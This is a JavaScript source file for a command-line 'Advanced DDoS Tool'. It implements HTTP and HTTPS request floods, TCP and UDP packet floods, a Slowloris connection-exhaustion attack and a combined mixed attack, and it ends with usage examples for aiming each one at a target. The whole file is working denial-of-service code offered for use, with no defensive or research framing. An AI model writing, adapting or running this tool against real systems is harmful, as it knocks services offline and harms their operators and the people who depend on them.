// advanced_ddos.js - Advanced DDoS Tool
const https = require('https');
const http = require('http');
const net = require('net');
const dns = require('dns');

class AdvancedDDoS {
    constructor() {
        this.attacks = new Map();
        this.userAgents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/537.36'
        ];
    }

    // HTTP Flood Attack
    async httpFlood(target, duration, threads = 50) {
        console.log(`🚀 Starting HTTP Flood on ${target} for ${duration}s with ${threads} threads`);
        
        const attackId = Date.now();
        this.attacks.set(attackId, { running: true });
        
        const endTime = Date.now() + (duration * 1000);
        
        for (let i = 0; i < threads; i++) {
            this._httpFloodThread(target, endTime, attackId, i);
        }
        
        setTimeout(() => {
            this.attacks.get(attackId).running = false;
            console.log(`⏹️ HTTP Flood attack ${attackId} completed`);
        }, duration * 1000);
        
        return attackId;
    }

    _httpFloodThread(target, endTime, attackId, threadId) {
        const makeRequest = () => {
            if (!this.attacks.get(attackId)?.running || Date.now() > endTime) return;
            
            const options = {
                hostname: target.replace('https://', '').replace('http://', '').split('/')[0],
                port: 80,
                path: '/',
                method: 'GET',
                headers: {
                    'User-Agent': this.userAgents[Math.floor(Math.random() * this.userAgents.length)],
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache'
                },
                timeout: 10000
            };
            
            const req = http.request(options, (res) => {
                // Request completed
                setTimeout(() => makeRequest(), 10);
            });
            
            req.on('error', (err) => {
                // Ignore errors and continue
                setTimeout(() => makeRequest(), 10);
            });
            
            req.on('timeout', () => {
                req.destroy();
                setTimeout(() => makeRequest(), 10);
            });
            
            req.end();
        };
        
        makeRequest();
    }

    // HTTPS Flood Attack
    async httpsFlood(target, duration, threads = 50) {
        console.log(`🔐 Starting HTTPS Flood on ${target} for ${duration}s with ${threads} threads`);
        
        const attackId = Date.now();
        this.attacks.set(attackId, { running: true });
        
        const endTime = Date.now() + (duration * 1000);
        
        for (let i = 0; i < threads; i++) {
            this._httpsFloodThread(target, endTime, attackId, i);
        }
        
        setTimeout(() => {
            this.attacks.get(attackId).running = false;
            console.log(`⏹️ HTTPS Flood attack ${attackId} completed`);
        }, duration * 1000);
        
        return attackId;
    }

    _httpsFloodThread(target, endTime, attackId, threadId) {
        const makeRequest = () => {
            if (!this.attacks.get(attackId)?.running || Date.now() > endTime) return;
            
            const options = {
                hostname: target.replace('https://', '').replace('http://', '').split('/')[0],
                port: 443,
                path: '/',
                method: 'GET',
                headers: {
                    'User-Agent': this.userAgents[Math.floor(Math.random() * this.userAgents.length)],
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache'
                },
                rejectUnauthorized: false,
                timeout: 10000
            };
            
            const req = https.request(options, (res) => {
                setTimeout(() => makeRequest(), 10);
            });
            
            req.on('error', (err) => {
                setTimeout(() => makeRequest(), 10);
            });
            
            req.on('timeout', () => {
                req.destroy();
                setTimeout(() => makeRequest(), 10);
            });
            
            req.end();
        };
        
        makeRequest();
    }

    // TCP Flood Attack
    async tcpFlood(target, port, duration, threads = 100) {
        console.log(`🔌 Starting TCP Flood on ${target}:${port} for ${duration}s with ${threads} threads`);
        
        const attackId = Date.now();
        this.attacks.set(attackId, { running: true });
        
        const endTime = Date.now() + (duration * 1000);
        
        for (let i = 0; i < threads; i++) {
            this._tcpFloodThread(target, port, endTime, attackId, i);
        }
        
        setTimeout(() => {
            this.attacks.get(attackId).running = false;
            console.log(`⏹️ TCP Flood attack ${attackId} completed`);
        }, duration * 1000);
        
        return attackId;
    }

    _tcpFloodThread(target, port, endTime, attackId, threadId) {
        const createConnection = () => {
            if (!this.attacks.get(attackId)?.running || Date.now() > endTime) return;
            
            const socket = new net.Socket();
            
            socket.connect(port, target, () => {
                // Send random data
                const data = Buffer.from(this._generateRandomData(1024));
                socket.write(data);
            });
            
            socket.on('error', (err) => {
                // Ignore errors
            });
            
            socket.on('close', () => {
                setTimeout(() => createConnection(), 10);
            });
            
            socket.setTimeout(5000, () => {
                socket.destroy();
            });
        };
        
        createConnection();
    }

    // UDP Flood Attack
    async udpFlood(target, port, duration, threads = 100) {
        console.log(`📡 Starting UDP Flood on ${target}:${port} for ${duration}s with ${threads} threads`);
        
        const attackId = Date.now();
        this.attacks.set(attackId, { running: true });
        
        const endTime = Date.now() + (duration * 1000);
        const dgram = require('dgram');
        
        for (let i = 0; i < threads; i++) {
            this._udpFloodThread(target, port, endTime, attackId, i, dgram);
        }
        
        setTimeout(() => {
            this.attacks.get(attackId).running = false;
            console.log(`⏹️ UDP Flood attack ${attackId} completed`);
        }, duration * 1000);
        
        return attackId;
    }

    _udpFloodThread(target, port, endTime, attackId, threadId, dgram) {
        const sendPackets = () => {
            if (!this.attacks.get(attackId)?.running || Date.now() > endTime) return;
            
            const client = dgram.createSocket('udp4');
            const data = Buffer.from(this._generateRandomData(512));
            
            client.send(data, port, target, (err) => {
                client.close();
                setTimeout(() => sendPackets(), 1);
            });
        };
        
        sendPackets();
    }

    // Slowloris Attack
    async slowloris(target, duration, sockets = 200) {
        console.log(`🐌 Starting Slowloris on ${target} for ${duration}s with ${sockets} sockets`);
        
        const attackId = Date.now();
        this.attacks.set(attackId, { running: true, sockets: [] });
        
        const endTime = Date.now() + (duration * 1000);
        const host = target.replace('https://', '').replace('http://', '').split('/')[0];
        
        // Create and maintain sockets
        this._maintainSlowlorisSockets(host, sockets, attackId, endTime);
        
        setTimeout(() => {
            this.attacks.get(attackId).running = false;
            // Close all sockets
            this.attacks.get(attackId).sockets.forEach(socket => {
                try { socket.destroy(); } catch(e) {}
            });
            console.log(`⏹️ Slowloris attack ${attackId} completed`);
        }, duration * 1000);
        
        return attackId;
    }

    _maintainSlowlorisSockets(host, socketCount, attackId, endTime) {
        const createSocket = (index) => {
            if (!this.attacks.get(attackId)?.running || Date.now() > endTime) return;
            
            try {
                const socket = net.createConnection(80, host, () => {
                    // Send partial headers
                    const headers = 
                        `GET / HTTP/1.1\r\n` +
                        `Host: ${host}\r\n` +
                        `User-Agent: ${this.userAgents[Math.floor(Math.random() * this.userAgents.length)]}\r\n` +
                        `Content-Length: ${Math.floor(Math.random() * 100000) + 1000}\r\n`;
                    
                    socket.write(headers);
                    
                    // Keep connection alive with partial data
                    const keepAlive = setInterval(() => {
                        if (!this.attacks.get(attackId)?.running) {
                            clearInterval(keepAlive);
                            return;
                        }
                        socket.write(`X-a: ${Math.random()}\r\n`);
                    }, 10000);
                    
                    this.attacks.get(attackId).sockets.push(socket);
                    
                    socket.on('close', () => {
                        clearInterval(keepAlive);
                        setTimeout(() => createSocket(index), 1000);
                    });
                    
                    socket.on('error', () => {
                        clearInterval(keepAlive);
                        setTimeout(() => createSocket(index), 1000);
                    });
                });
                
                socket.setTimeout(30000, () => {
                    socket.destroy();
                });
                
            } catch (error) {
                setTimeout(() => createSocket(index), 1000);
            }
        };
        
        for (let i = 0; i < socketCount; i++) {
            setTimeout(() => createSocket(i), i * 10);
        }
    }

    // Mixed Attack - All methods combined
    async mixedAttack(target, duration) {
        console.log(`💥 Starting MIXED Attack on ${target} for ${duration}s`);
        
        const attacks = [];
        
        attacks.push(await this.httpFlood(target, duration, 30));
        attacks.push(await this.httpsFlood(target, duration, 30));
        attacks.push(await this.tcpFlood(target.split(':')[0], 80, duration, 50));
        attacks.push(await this.slowloris(target, duration, 100));
        
        return attacks;
    }

    // Stop specific attack
    stopAttack(attackId) {
        if (this.attacks.has(attackId)) {
            this.attacks.get(attackId).running = false;
            console.log(`⏹️ Stopped attack ${attackId}`);
            return true;
        }
        console.log(`❌ Attack ${attackId} not found`);
        return false;
    }

    // Stop all attacks
    stopAllAttacks() {
        this.attacks.forEach((attack, id) => {
            attack.running = false;
        });
        console.log(`🛑 All attacks stopped`);
        this.attacks.clear();
    }

    // List active attacks
    listAttacks() {
        console.log('\n📊 Active Attacks:');
        this.attacks.forEach((attack, id) => {
            console.log(`   ${id}: ${attack.running ? 'Running' : 'Stopped'}`);
        });
    }

    // Generate random data for flooding
    _generateRandomData(size) {
        const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
        let result = '';
        for (let i = 0; i < size; i++) {
            result += chars.charAt(Math.floor(Math.random() * chars.length));
        }
        return result;
    }
}

// Command Line Interface
if (require.main === module) {
    const ddos = new AdvancedDDoS();
    const args = process.argv.slice(2);
    
    if (args.length < 2) {
        console.log(`
🎯 Advanced DDoS Tool - Usage:

HTTP Flood:
  node advanced_ddos.js http <url> <duration> [threads]
  Example: node advanced_ddos.js http://example.com 60 50

HTTPS Flood:
  node advanced_ddos.js https <url> <duration> [threads]
  Example: node advanced_ddos.js https://example.com 60 50

TCP Flood:
  node advanced_ddos.js tcp <ip> <port> <duration> [threads]
  Example: node advanced_ddos.js tcp 192.168.1.1 80 60 100

UDP Flood:
  node advanced_ddos.js udp <ip> <port> <duration> [threads]
  Example: node advanced_ddos.js udp 192.168.1.1 53 60 100

Slowloris:
  node advanced_ddos.js slowloris <url> <duration> [sockets]
  Example: node advanced_ddos.js slowloris http://example.com 60 200

Mixed Attack:
  node advanced_ddos.js mixed <url> <duration>
  Example: node advanced_ddos.js mixed http://example.com 60

Stop Attack:
  node advanced_ddos.js stop <attackId>

Stop All:
  node advanced_ddos.js stopall

List Attacks:
  node advanced_ddos.js list
        `);
        process.exit(1);
    }
    
    const command = args[0];
    
    switch (command) {
        case 'http':
            ddos.httpFlood(args[1], parseInt(args[2]), parseInt(args[3]) || 50);
            break;
        case 'https':
            ddos.httpsFlood(args[1], parseInt(args[2]), parseInt(args[3]) || 50);
            break;
        case 'tcp':
            ddos.tcpFlood(args[1], parseInt(args[2]), parseInt(args[3]), parseInt(args[4]) || 100);
            break;
        case 'udp':
            ddos.udpFlood(args[1], parseInt(args[2]), parseInt(args[3]), parseInt(args[4]) || 100);
            break;
        case 'slowloris':
            ddos.slowloris(args[1], parseInt(args[2]), parseInt(args[3]) || 200);
            break;
        case 'mixed':
            ddos.mixedAttack(args[1], parseInt(args[2]));
            break;
        case 'stop':
            ddos.stopAttack(parseInt(args[1]));
            break;
        case 'stopall':
            ddos.stopAllAttacks();
            break;
        case 'list':
            ddos.listAttacks();
            break;
        default:
            console.log('❌ Unknown command');
    }
}

module.exports = AdvancedDDoS;